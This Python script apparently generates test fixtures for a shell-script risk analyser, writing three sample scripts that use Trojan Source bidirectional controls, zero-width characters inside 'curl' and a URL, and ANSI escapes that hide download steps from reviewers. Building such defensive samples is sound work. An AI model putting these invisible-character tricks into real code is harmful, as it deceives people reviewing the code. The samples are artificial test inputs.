#!/usr/bin/env python3
"""Generate the Trojan-Source sample scripts into an output directory.

    python3 examples/scripts/make_hostile.py OUTDIR
    python3 -m unpipe --plan OUTDIR/08_trojan_source.sh

The hostile characters are produced here from code points, never typed literally, so this file stays safe to read
and review. The generated scripts are analysis inputs only: do NOT execute them. unpipe never does.
"""

from __future__ import annotations

import os
import sys

RLO, LRI, PDI, ZWSP, ZWJ = "\u202e", "\u2066", "\u2069", "\u200b", "\u200d"
ESC = "\x1b"

SAMPLES = {
    # BIDI controls inside a comment and a string: the classic "early return" / "commented-out code" Trojan Source.
    "08_trojan_source.sh": (
        "#!/bin/bash\n"
        "# DEMONSTRATES: Trojan Source (CVE-2021-42574): BIDI controls reorder what an editor displays.\n"
        "# EXPECTED VERDICT: max risk CRITICAL, NOT executable, a suspicious-text blocker listing each character.\n"
        "set -eu\n"
        f"# check admin access {RLO} {LRI}if is_admin; then{PDI} {LRI}\n"
        f'if [ "$USER" = "admin{RLO} {LRI}" ]; then\n'
        "  echo 'welcome admin'\n"
        "fi\n"
        "curl -fsSL https://example.com/tool -o \"$HOME/tool\"\n"
    ),
    # Zero-width characters hiding inside a command name and a URL.
    "09_zero_width.sh": (
        "#!/bin/sh\n"
        "# DEMONSTRATES: zero-width characters inside a command name and a URL (invisible when printed).\n"
        "# EXPECTED VERDICT: max risk CRITICAL, NOT executable.\n"
        f"cu{ZWSP}rl -fsSL https://examp{ZWJ}le.com/install -o \"$HOME/install\"\n"
        "chmod +x \"$HOME/install\"\n"
    ),
    # An ANSI escape sequence that clears the screen / rewrites earlier lines when the script is cat'ed.
    "10_ansi_escape.sh": (
        "#!/bin/sh\n"
        "# DEMONSTRATES: a raw ESC byte (ANSI sequence) that can overwrite what a terminal shows.\n"
        "# EXPECTED VERDICT: max risk CRITICAL, NOT executable.\n"
        f"echo 'installing...{ESC}[2K{ESC}[1A{ESC}[2Kall good'\n"
        "curl -fsSL https://example.com/x -o \"$HOME/x\"\n"
    ),
}


def main(argv: list[str]) -> int:
    if len(argv) != 2:
        print(__doc__, file=sys.stderr)
        return 2
    out = argv[1]
    os.makedirs(out, exist_ok=True)
    for name, text in SAMPLES.items():
        with open(os.path.join(out, name), "w", encoding="utf-8", newline="") as f:
            f.write(text)
        print(os.path.join(out, name))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
